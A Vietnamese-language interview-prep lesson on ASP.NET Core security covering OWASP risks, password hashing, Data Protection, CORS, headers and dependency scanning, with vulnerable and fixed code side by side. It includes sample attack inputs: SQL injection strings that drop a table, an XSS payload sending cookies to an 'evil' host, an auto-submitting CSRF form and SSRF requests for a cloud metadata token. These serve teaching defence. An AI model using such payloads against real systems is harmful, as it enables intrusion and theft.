# Tuần 7 · Ngày 6 – Bảo mật

::: info Hôm nay học gì
Một lỗ hổng bảo mật có thể gây thiệt hại lớn hơn mọi bug chức năng cộng lại. Phỏng vấn Senior thường hỏi: IDOR là gì và chặn thế nào, lưu mật khẩu ra sao, CORS có phải cơ chế bảo mật không, và bạn đưa bảo mật vào quy trình (pipeline, code review) như thế nào. Hôm nay đi qua các lỗi OWASP hay gặp nhất với code tấn công và code phòng thủ trong ASP.NET Core. Thời lượng: ~90 phút.
:::

## Checklist hôm nay

<Task id="w7-16">OWASP Top 10: injection, broken access control (IDOR), XSS, CSRF, SSRF</Task>

<Task id="w7-17">Lưu mật khẩu (hash + salt: PBKDF2/Argon2), Data Protection API</Task>

<Task id="w7-18">CORS, security headers, quét dependency (<code>dotnet list package --vulnerable</code>)</Task>

## 1. OWASP Top 10: injection, IDOR, XSS, CSRF, SSRF

**OWASP Top 10** là danh sách 10 nhóm rủi ro bảo mật web phổ biến nhất do tổ chức OWASP công bố định kỳ (bản 2021 đang được dùng rộng rãi). Đứng đầu là **A01 Broken Access Control**, sau đó là lỗi mã hoá, injection, thiết kế không an toàn, cấu hình sai, thành phần có lỗ hổng, lỗi xác thực, lỗi toàn vẹn dữ liệu/phần mềm, thiếu log & giám sát, và SSRF.

### 1.1. Injection (SQL injection)

**Là gì**: dữ liệu người dùng được ghép thẳng vào câu lệnh (SQL, shell, LDAP), khiến dữ liệu bị hiểu thành **lệnh**.

```csharp
// ❌ NGUY HIỂM: nối chuỗi
var sql = $"SELECT * FROM Orders WHERE CustomerName = '{name}'";
// name = "x' OR 1=1 --"  → trả toàn bộ đơn hàng
// name = "x'; DROP TABLE Orders; --" → xoá bảng
var orders = db.Orders.FromSqlRaw(sql).ToList();
```

**Phòng**: luôn **tham số hoá** — DB nhận câu lệnh và dữ liệu riêng biệt, dữ liệu không bao giờ được thực thi.

```csharp
// ✅ LINQ: EF Core tự tham số hoá
var a = await db.Orders.Where(o => o.CustomerName == name).ToListAsync();

// ✅ FromSql với interpolated string: EF Core biến {name} thành tham số @p0
var b = await db.Orders.FromSql($"SELECT * FROM Orders WHERE CustomerName = {name}").ToListAsync();

// ✅ Dapper: tham số
var c = await conn.QueryAsync<Order>(
    "SELECT * FROM Orders WHERE CustomerName = @name", new { name });

// ⚠️ Tên cột/bảng KHÔNG tham số hoá được → dùng whitelist
var allowed = new Dictionary<string, string> { ["date"] = "CreatedAt", ["total"] = "Total" };
if (!allowed.TryGetValue(sortBy, out var column)) column = "CreatedAt";
```

::: warning Bẫy `FromSql` vs `FromSqlRaw`
`FromSql($"...{x}")` an toàn vì nhận `FormattableString`. `FromSqlRaw($"...{x}")` thì **không** — chuỗi đã được nội suy xong trước khi EF Core thấy. Nhìn thấy `FromSqlRaw`/`ExecuteSqlRaw` kèm `$"` trong code review là phải dừng lại.
:::

### 1.2. Broken access control và IDOR

**IDOR** (Insecure Direct Object Reference): API dùng Id từ client mà không kiểm người gọi có quyền với đối tượng đó.

```
GET /v1/orders/1001   (Hoon đăng nhập, đơn 1001 của Hoon)  → 200 ✓
GET /v1/orders/1002   (đơn của người khác)                → 200 ✗ LỘ DỮ LIỆU
```

Xác thực (authentication — "bạn là ai") **không** đủ; cần phân quyền (authorization — "bạn được làm gì với **đối tượng này**").

```csharp
// ❌ Chỉ kiểm đã đăng nhập
app.MapGet("/v1/orders/{id:guid}", async (Guid id, OrderingDbContext db) =>
    await db.Orders.FindAsync(id) is { } o ? Results.Ok(o) : Results.NotFound())
   .RequireAuthorization();

// ✅ Cách 1: lọc theo chủ sở hữu ngay trong query
app.MapGet("/v1/orders/{id:guid}", async (Guid id, ClaimsPrincipal user, OrderingDbContext db) =>
{
    var userId = user.FindFirstValue(ClaimTypes.NameIdentifier);
    var order = await db.Orders.AsNoTracking()
        .FirstOrDefaultAsync(o => o.Id == id && o.OwnerId == userId);
    return order is null ? Results.NotFound() : Results.Ok(order); // 404: không lộ là đơn có tồn tại
}).RequireAuthorization();
```

Cách 2 — **resource-based authorization**, khi rule phức tạp (chủ đơn hoặc nhân viên CSKH cùng tenant):

```csharp
public sealed class OrderOwnerRequirement : IAuthorizationRequirement;

public sealed class OrderOwnerHandler : AuthorizationHandler<OrderOwnerRequirement, Order>
{
    protected override Task HandleRequirementAsync(
        AuthorizationHandlerContext ctx, OrderOwnerRequirement req, Order order)
    {
        var userId = ctx.User.FindFirstValue(ClaimTypes.NameIdentifier);
        var isOwner = order.OwnerId == userId;
        var isSupportSameTenant = ctx.User.IsInRole("Support")
                                  && ctx.User.FindFirstValue("tenant") == order.TenantId;
        if (isOwner || isSupportSameTenant) ctx.Succeed(req);
        return Task.CompletedTask;
    }
}

// Program.cs
builder.Services.AddAuthorizationBuilder()
    .AddPolicy("OrderOwner", p => p.AddRequirements(new OrderOwnerRequirement()));
builder.Services.AddSingleton<IAuthorizationHandler, OrderOwnerHandler>();

// Endpoint
app.MapGet("/v1/orders/{id:guid}", async (Guid id, ClaimsPrincipal user,
    IAuthorizationService auth, OrderingDbContext db) =>
{
    var order = await db.Orders.FindAsync(id);
    if (order is null) return Results.NotFound();
    var result = await auth.AuthorizeAsync(user, order, "OrderOwner");
    return result.Succeeded ? Results.Ok(order) : Results.NotFound();
}).RequireAuthorization();
```

Cách 3 — với hệ multi-tenant, thêm **global query filter** EF Core `HasQueryFilter(o => o.TenantId == _tenant.Id)` để mọi query tự lọc, tránh quên.

Những dạng broken access control khác: **mass assignment** (client gửi `"isAdmin": true` và model binding gán vào entity — dùng DTO riêng cho input), leo thang quyền qua endpoint admin không gắn policy, kiểm quyền chỉ ở frontend.

### 1.3. XSS – Cross-Site Scripting

**Là gì**: kẻ tấn công chèn JavaScript vào trang mà người khác xem (vd: comment chứa `<script>fetch('//evil?c='+document.cookie)</script>`). Script chạy trong trình duyệt nạn nhân với quyền của site → đánh cắp token, thao tác thay người dùng.

Các loại: **stored** (lưu DB rồi hiển thị cho người khác), **reflected** (phản chiếu từ query string), **DOM-based** (JS phía client tự chèn).

**Phòng**:
- **Encode đầu ra** theo ngữ cảnh. Razor tự HTML-encode `@model.Name`; React/Angular cũng tự encode. Nguy hiểm khi bỏ qua cơ chế này: `@Html.Raw(...)`, `dangerouslySetInnerHTML`, `innerHTML`.
- Nếu buộc phải nhận HTML (trình soạn thảo rich text): **sanitize** bằng thư viện whitelist (vd: HtmlSanitizer) trước khi lưu/hiển thị.
- **Content-Security-Policy** chặn script inline và nguồn lạ (mục 3).
- Cookie phiên đặt `HttpOnly` để JS không đọc được.
- API JSON trả `Content-Type: application/json` đúng — trình duyệt không render như HTML.

```csharp
using System.Text.Encodings.Web;

// Khi tự ghép HTML (email template...) phải encode
var safe = HtmlEncoder.Default.Encode(userInput);   // "<script>" → "&lt;script&gt;"
```

### 1.4. CSRF – Cross-Site Request Forgery

**Là gì**: nạn nhân đang đăng nhập bank.com (cookie phiên còn hạn), vào evil.com chứa form tự submit tới `bank.com/transfer`. Trình duyệt **tự đính cookie** → bank.com tưởng nạn nhân thực hiện.

```html
<!-- trên evil.com -->
<form action="https://bank.com/transfer" method="post">
  <input name="to" value="attacker"><input name="amount" value="10000000">
</form>
<script>document.forms[0].submit()</script>
```

**Phòng**:
- **Anti-forgery token**: server phát token gắn với phiên, form hợp lệ phải gửi kèm; evil.com không đọc được token. ASP.NET Core MVC/Razor Pages tự bật cho form; minimal API dùng `app.UseAntiforgery()` + endpoint nhận form tự kiểm từ .NET 8.
- Cookie `SameSite=Lax` (mặc định của trình duyệt hiện đại) hoặc `Strict` → cookie không gửi kèm POST từ site khác.
- Không dùng GET cho thao tác thay đổi dữ liệu.

**API dùng Bearer token trong header `Authorization`** (SPA/mobile) về bản chất **không bị CSRF** vì trình duyệt không tự đính header đó. CSRF chỉ là vấn đề khi xác thực bằng **cookie**. Đây là câu hỏi bẫy hay gặp.

### 1.5. SSRF – Server-Side Request Forgery

**Là gì**: API nhận URL từ người dùng rồi **server** đi tải (webhook, "nhập ảnh từ URL", preview link). Kẻ tấn công đưa URL nội bộ:

```
POST /v1/products/import-image  { "url": "http://169.254.169.254/metadata/identity/oauth2/token?..." }
→ server (trong cloud) gọi metadata endpoint, lấy access token của managed identity
POST ... { "url": "http://localhost:6379/" }   → dò dịch vụ nội bộ
```

**Phòng**:
- **Whitelist** domain/scheme được phép (tốt nhất).
- Resolve DNS rồi **chặn IP nội bộ**: loopback, private (10/8, 172.16/12, 192.168/16), link-local 169.254/16, IPv6 tương ứng — và kiểm **sau mỗi redirect** (hoặc tắt auto redirect), chống DNS rebinding bằng cách kiểm IP tại thời điểm kết nối.
- Chạy tác vụ tải ngoài ở network bị cô lập (egress proxy).

```csharp
using System.Net;
using System.Net.Sockets;

public static class SsrfGuard
{
    // Kiểm IP ngay lúc kết nối (chống DNS rebinding) bằng SocketsHttpHandler.ConnectCallback
    public static HttpClient CreateSafeClient() => new(new SocketsHttpHandler
    {
        AllowAutoRedirect = false,                 // tự xử lý redirect nếu cần, kiểm lại từng bước
        ConnectCallback = async (ctx, ct) =>
        {
            var addresses = await Dns.GetHostAddressesAsync(ctx.DnsEndPoint.Host, ct);
            var ip = addresses.FirstOrDefault(a => !IsInternal(a))
                     ?? throw new HttpRequestException("Địa chỉ nội bộ bị chặn");
            var socket = new Socket(SocketType.Stream, ProtocolType.Tcp) { NoDelay = true };
            await socket.ConnectAsync(new IPEndPoint(ip, ctx.DnsEndPoint.Port), ct);
            return new NetworkStream(socket, ownsSocket: true);
        }
    }) { Timeout = TimeSpan.FromSeconds(10) };

    private static bool IsInternal(IPAddress ip)
    {
        if (IPAddress.IsLoopback(ip)) return true;
        if (ip.IsIPv4MappedToIPv6) ip = ip.MapToIPv4();
        if (ip.AddressFamily == AddressFamily.InterNetworkV6)
            return ip.IsIPv6LinkLocal || ip.IsIPv6SiteLocal || ip.IsIPv6UniqueLocal;
        var b = ip.GetAddressBytes();
        return b[0] == 10
            || (b[0] == 172 && b[1] >= 16 && b[1] <= 31)
            || (b[0] == 192 && b[1] == 168)
            || (b[0] == 169 && b[1] == 254)   // cloud metadata
            || b[0] == 0 || b[0] == 127;
    }
}
```

### 1.6. Bảng tóm tắt

| Lỗi | Bản chất | Phòng chính |
|---|---|---|
| Injection | Dữ liệu thành lệnh | Tham số hoá, whitelist tên cột |
| IDOR | Không kiểm quyền trên đối tượng | Lọc theo owner/tenant, resource-based auth |
| XSS | Script chèn vào trang | Encode đầu ra, sanitize, CSP |
| CSRF | Trình duyệt tự gửi cookie | Anti-forgery token, SameSite |
| SSRF | Server gọi URL do user chỉ định | Whitelist, chặn IP nội bộ |

## 2. Lưu mật khẩu và Data Protection API

### 2.1. Vì sao không mã hoá, không SHA-256?

- **Mã hoá** (encryption) là hai chiều — ai có khoá giải mã được toàn bộ mật khẩu. Mật khẩu chỉ cần **xác minh**, không cần đọc lại → dùng **hash** một chiều.
- **Hash nhanh** (MD5, SHA-1, SHA-256) được thiết kế để nhanh: GPU tính hàng tỉ SHA-256 mỗi giây → lộ DB là brute-force/dictionary ra mật khẩu yếu trong vài phút.
- **Không có salt** → hai user cùng mật khẩu có cùng hash, và kẻ tấn công dùng **rainbow table** (bảng hash tính sẵn).

Giải pháp: **hàm dẫn xuất khoá chậm, có salt, có tham số chi phí**:

| Thuật toán | Đặc điểm | Ghi chú |
|---|---|---|
| Argon2id | Tốn RAM (memory-hard) → khó dùng GPU/ASIC | Khuyến nghị hàng đầu của OWASP |
| bcrypt | Tốn CPU, giới hạn 72 byte | Lâu đời, vẫn tốt |
| PBKDF2 | Lặp HMAC nhiều vòng | Có sẵn trong .NET, chuẩn FIPS |

**Salt**: chuỗi ngẫu nhiên riêng cho mỗi user (16 byte), lưu cùng hash — không bí mật, mục đích là làm mỗi hash duy nhất. **Pepper** (tuỳ chọn): khoá bí mật chung lưu ngoài DB (Key Vault).

### 2.2. PBKDF2 với API có sẵn của .NET

```csharp
using System.Security.Cryptography;

public static class PasswordHasher
{
    private const int SaltSize = 16;          // 128 bit
    private const int HashSize = 32;          // 256 bit
    private const int Iterations = 600_000;   // mức OWASP khuyến nghị cho PBKDF2-HMAC-SHA256
    private static readonly HashAlgorithmName Algo = HashAlgorithmName.SHA256;

    // Định dạng lưu: "v1.{iterations}.{salt base64}.{hash base64}" → đổi tham số sau này vẫn verify được
    public static string Hash(string password)
    {
        var salt = RandomNumberGenerator.GetBytes(SaltSize);
        var hash = Rfc2898DeriveBytes.Pbkdf2(password, salt, Iterations, Algo, HashSize);
        return $"v1.{Iterations}.{Convert.ToBase64String(salt)}.{Convert.ToBase64String(hash)}";
    }

    public static bool Verify(string password, string stored, out bool needsRehash)
    {
        needsRehash = false;
        var parts = stored.Split('.');
        if (parts.Length != 4 || parts[0] != "v1") return false;

        var iterations = int.Parse(parts[1]);
        var salt = Convert.FromBase64String(parts[2]);
        var expected = Convert.FromBase64String(parts[3]);

        var actual = Rfc2898DeriveBytes.Pbkdf2(password, salt, iterations, Algo, expected.Length);

        // So sánh thời gian hằng → không lộ thông tin qua timing attack
        var ok = CryptographicOperations.FixedTimeEquals(actual, expected);
        needsRehash = ok && iterations < Iterations;   // tăng chi phí dần khi user đăng nhập
        return ok;
    }
}
```

Trong thực tế, **ưu tiên không tự viết**: ASP.NET Core Identity có `PasswordHasher<TUser>` (PBKDF2-HMAC-SHA512, 100.000 vòng trong định dạng V3 hiện tại, tự rehash khi tham số đổi) — dùng được độc lập không cần toàn bộ Identity. Argon2 không có trong BCL, dùng package như `Konscious.Security.Cryptography.Argon2` hoặc `Isopoh.Cryptography.Argon2`. Tốt nhất: giao cho identity provider (Entra ID, Keycloak, Duende IdentityServer) và bật MFA.

Bổ sung bắt buộc: rate limit + khoá tạm đăng nhập sai nhiều lần, thông báo lỗi chung ("sai email hoặc mật khẩu") để không lộ email tồn tại, kiểm mật khẩu bị lộ (Have I Been Pwned k-anonymity), không giới hạn độ dài quá ngắn.

### 2.3. Data Protection API

**Là gì**: API mã hoá đối xứng có sẵn trong ASP.NET Core, dùng để **bảo vệ dữ liệu ngắn hạn mà chính app cần đọc lại**: cookie xác thực, anti-forgery token, TempData, token reset mật khẩu, query string nhạy cảm. Nó lo **quản lý khoá** (sinh, xoay vòng mặc định 90 ngày, lưu trữ, mã hoá khoá) — phần khó nhất của mật mã ứng dụng.

```csharp
using Microsoft.AspNetCore.DataProtection;

public sealed class UnsubscribeLinkService(IDataProtectionProvider provider)
{
    // "Purpose" tách biệt: dữ liệu bảo vệ cho mục đích này không giải được ở mục đích khác
    private readonly ITimeLimitedDataProtector _protector =
        provider.CreateProtector("Ordering.Unsubscribe.v1").ToTimeLimitedDataProtector();

    public string CreateToken(Guid customerId) =>
        _protector.Protect(customerId.ToString(), lifetime: TimeSpan.FromDays(7));

    public Guid? ReadToken(string token)
    {
        try { return Guid.Parse(_protector.Unprotect(token)); }
        catch (System.Security.Cryptography.CryptographicException) { return null; } // giả mạo/hết hạn
    }
}
```

::: danger Bẫy khi chạy nhiều instance / container
Mặc định key ring lưu ở file system local của container. Chạy 3 pod → mỗi pod có khoá riêng → cookie do pod A tạo, pod B không giải được → người dùng bị đăng xuất ngẫu nhiên, lỗi anti-forgery. Restart container → mất khoá. Phải **lưu key ring dùng chung** và **mã hoá khoá**:
:::

```csharp
// Package: Azure.Extensions.AspNetCore.DataProtection.Blobs + .Keys
builder.Services.AddDataProtection()
    .SetApplicationName("ordering")   // các app cùng tên chia sẻ được cookie
    .PersistKeysToAzureBlobStorage(new Uri(builder.Configuration["DataProtection:BlobUri"]!),
                                   new DefaultAzureCredential())
    .ProtectKeysWithAzureKeyVault(new Uri(builder.Configuration["DataProtection:KeyId"]!),
                                  new DefaultAzureCredential());
// Lựa chọn khác: PersistKeysToStackExchangeRedis, PersistKeysToDbContext
```

Data Protection **không** dùng để lưu dữ liệu lâu dài (số thẻ, CCCD trong DB nhiều năm) — khoá cũ có thể bị thu hồi. Dữ liệu lâu dài dùng mã hoá cột (Always Encrypted, TDE) hoặc envelope encryption với Key Vault.

## 3. CORS, security headers, quét dependency

### 3.1. CORS – hiểu đúng bản chất

**Same-Origin Policy** (SOP) của trình duyệt: JS trên `https://shop.com` không được **đọc response** từ origin khác (`https://api.shop.com` — khác host là khác origin). **CORS** (Cross-Origin Resource Sharing) là cách **server nới lỏng** SOP: trả header `Access-Control-Allow-Origin` cho biết origin nào được đọc.

Với request "không đơn giản" (method PUT/DELETE, header `Authorization`, JSON content type), trình duyệt gửi **preflight** `OPTIONS` trước để hỏi.

```
 Browser (shop.com)                       API (api.shop.com)
   │ OPTIONS /orders                         │
   │ Origin: https://shop.com                │
   │ Access-Control-Request-Method: POST ───>│
   │<── 204  Access-Control-Allow-Origin: https://shop.com
   │         Access-Control-Allow-Methods: POST
   │ POST /orders (request thật) ───────────>│
```

::: warning Hiểu lầm kinh điển
CORS **không** phải cơ chế bảo vệ API. Nó chỉ là trình duyệt tự giới hạn JS. `curl`, Postman, server khác gọi API thoải mái bất kể CORS. API vẫn phải có authentication/authorization. CORS cấu hình sai (cho mọi origin + credentials) thì **giảm** bảo mật vì site độc đọc được dữ liệu của người dùng đã đăng nhập.
:::

```csharp
builder.Services.AddCors(o => o.AddPolicy("spa", p => p
    .WithOrigins("https://shop.example.com", "https://admin.example.com") // whitelist cụ thể
    .WithMethods("GET", "POST", "PUT", "DELETE")
    .WithHeaders("Authorization", "Content-Type")
    .SetPreflightMaxAge(TimeSpan.FromHours(1))));   // trình duyệt cache preflight

var app = builder.Build();
app.UseCors("spa");     // đặt sau UseRouting (nếu có), trước UseAuthentication/UseAuthorization
```

Không được: `AllowAnyOrigin()` cùng `AllowCredentials()` (ASP.NET Core sẽ báo lỗi); phản chiếu nguyên `Origin` của request thành header Allow-Origin; regex whitelist lỏng (`*.example.com` khớp cả `example.com.evil.net`).

### 3.2. Security headers

| Header | Tác dụng |
|---|---|
| `Strict-Transport-Security` | Buộc HTTPS (HSTS) |
| `Content-Security-Policy` | Giới hạn nguồn script/style → giảm XSS |
| `X-Content-Type-Options: nosniff` | Không đoán MIME |
| `X-Frame-Options: DENY` / CSP `frame-ancestors` | Chống clickjacking |
| `Referrer-Policy` | Hạn chế lộ URL qua Referer |

```csharp
var app = builder.Build();

if (!app.Environment.IsDevelopment())
{
    app.UseHsts();             // Strict-Transport-Security (mặc định max-age 30 ngày)
}
app.UseHttpsRedirection();

// Middleware tự viết thêm header cho mọi response
app.Use(async (ctx, next) =>
{
    var h = ctx.Response.Headers;
    h["X-Content-Type-Options"] = "nosniff";
    h["X-Frame-Options"] = "DENY";
    h["Referrer-Policy"] = "strict-origin-when-cross-origin";
    // API thuần JSON: CSP chặt nhất
    h["Content-Security-Policy"] = "default-src 'none'; frame-ancestors 'none'";
    h.Remove("Server");        // bớt lộ thông tin công nghệ (Kestrel: AddServerHeader = false)
    await next();
});
```

Thêm: tắt header `Server` của Kestrel bằng `builder.WebHost.ConfigureKestrel(o => o.AddServerHeader = false)`; không trả stack trace ra ngoài (dùng `ProblemDetails`, `UseExceptionHandler`); log không chứa mật khẩu/token/số thẻ.

### 3.3. Quét dependency

Phần lớn code chạy trong app là **thư viện bên thứ ba** — OWASP gọi là "A06 Vulnerable and Outdated Components". Ví dụ nổi tiếng: Log4Shell (Java), các CVE của `System.Text.Encodings.Web`, `Newtonsoft.Json` cũ.

```bash
# Liệt kê package có lỗ hổng đã biết (dữ liệu từ GitHub Advisory Database qua nuget.org)
dotnet list package --vulnerable --include-transitive

# Xem package lỗi thời
dotnet list package --outdated
```

Ví dụ output:

```text
Project `Ordering.Api` has the following vulnerable packages
   [net9.0]:
   Transitive Package              Resolved   Severity   Advisory URL
   > System.Text.Json              8.0.0      High       https://github.com/advisories/GHSA-...
```

`--include-transitive` rất quan trọng: lỗ hổng hay nằm ở **package gián tiếp** (package bạn dùng phụ thuộc vào nó). Cách sửa: nâng package trực tiếp, hoặc tham chiếu trực tiếp phiên bản đã vá của package gián tiếp (với Central Package Management dùng `CentralPackageTransitivePinningEnabled`).

**NuGet Audit** (từ .NET 8 SDK) tự chạy khi `restore`, sinh cảnh báo NU1901 (low) đến NU1904 (critical). Cấu hình trong `Directory.Build.props`:

```xml
<PropertyGroup>
  <NuGetAudit>true</NuGetAudit>
  <NuGetAuditMode>all</NuGetAuditMode>          <!-- quét cả transitive -->
  <NuGetAuditLevel>moderate</NuGetAuditLevel>
  <WarningsAsErrors>$(WarningsAsErrors);NU1903;NU1904</WarningsAsErrors> <!-- high/critical làm fail build -->
</PropertyGroup>
```

Kết hợp trong quy trình: Dependabot/Renovate tự mở PR nâng phiên bản; `packages.lock.json` + `--locked-mode`; quét image bằng Trivy (bắt cả lỗ hổng của OS trong base image); SAST bằng CodeQL; secret scanning. Đây là "shift-left security" — đưa bảo mật vào sớm trong pipeline (Ngày 5).

## Tự kiểm tra

<details class="qa"><summary>Dùng GUID thay cho Id tự tăng có chống được IDOR không?</summary>

Không. GUID khó đoán chỉ giảm khả năng dò, nhưng Id vẫn có thể lộ (URL chia sẻ, log, response khác). Phải kiểm quyền ở server cho mọi truy cập đối tượng: lọc theo owner/tenant trong query, resource-based authorization, global query filter. Trả 404 thay vì 403 để không lộ sự tồn tại.

</details>

<details class="qa"><summary>API dùng JWT trong header Authorization có cần chống CSRF không?</summary>

Về cơ bản không: CSRF lợi dụng việc trình duyệt tự đính cookie, còn header `Authorization` phải do JS của chính site đặt vào. Nếu lưu JWT trong cookie để trình duyệt tự gửi thì lại cần chống CSRF (SameSite, anti-forgery). Lưu token trong localStorage thì tránh CSRF nhưng dễ bị đánh cắp khi có XSS — đánh đổi; mô hình BFF với cookie HttpOnly + SameSite thường được khuyến nghị cho SPA.

</details>

<details class="qa"><summary>Vì sao không dùng SHA-256 + salt để lưu mật khẩu?</summary>

SHA-256 quá nhanh: GPU tính hàng tỉ hash mỗi giây, salt chỉ chống rainbow table chứ không làm chậm brute-force từng tài khoản. Cần hàm chậm có tham số chi phí (Argon2id memory-hard, bcrypt, PBKDF2 nhiều vòng) để mỗi lần đoán tốn kém, và tăng chi phí dần theo phần cứng (rehash khi user đăng nhập).

</details>

<details class="qa"><summary>Chạy ASP.NET Core nhiều pod thì người dùng bị đăng xuất ngẫu nhiên — nguyên nhân?</summary>

Key ring Data Protection lưu cục bộ trong từng pod: cookie mã hoá bởi pod A không giải được ở pod B; restart pod mất khoá. Sửa: `PersistKeysTo...` vào storage dùng chung (Blob, Redis, DB), `ProtectKeysWith...` (Key Vault), `SetApplicationName` giống nhau.

</details>

<details class="qa"><summary>CORS có bảo vệ API khỏi bị gọi trái phép không?</summary>

Không. CORS là trình duyệt tự giới hạn JS đọc response khác origin; công cụ ngoài trình duyệt bỏ qua hoàn toàn. API vẫn cần authentication/authorization, rate limiting. CORS cấu hình lỏng (mọi origin + credentials) còn mở cửa cho site độc đọc dữ liệu người dùng.

</details>

<details class="qa"><summary>Bạn đưa bảo mật vào quy trình phát triển của team thế nào?</summary>

Shift-left: NuGet Audit + `dotnet list package --vulnerable` fail build, Dependabot/Renovate, CodeQL, secret scanning + push protection, Trivy quét image, checklist bảo mật trong code review (kiểm quyền, tham số hoá, log dữ liệu nhạy cảm), integration test cho IDOR, threat modeling cho tính năng nhạy cảm, pentest định kỳ, OIDC thay secret.

</details>

## Nhớ nhanh

- Broken access control là rủi ro số 1: kiểm quyền trên **đối tượng**, lọc theo owner/tenant, trả 404.
- Injection: luôn tham số hoá; `FromSql` an toàn, `FromSqlRaw` + nội suy thì không; tên cột dùng whitelist.
- XSS: encode đầu ra, tránh `Html.Raw`/`innerHTML`, CSP, cookie HttpOnly.
- CSRF chỉ xảy ra khi xác thực bằng cookie; anti-forgery + SameSite.
- SSRF: whitelist, chặn IP nội bộ/metadata 169.254.169.254, kiểm IP lúc kết nối.
- Mật khẩu: Argon2id/bcrypt/PBKDF2 + salt, `FixedTimeEquals`, rehash khi tăng chi phí; ưu tiên Identity/IdP.
- Data Protection: dùng chung key ring giữa các pod, mã hoá khoá bằng Key Vault.
- CORS không phải bảo mật API; headers: HSTS, CSP, nosniff, frame-ancestors; quét dependency có `--include-transitive`.

[← Về Tuần 7](/weeks/week-7)
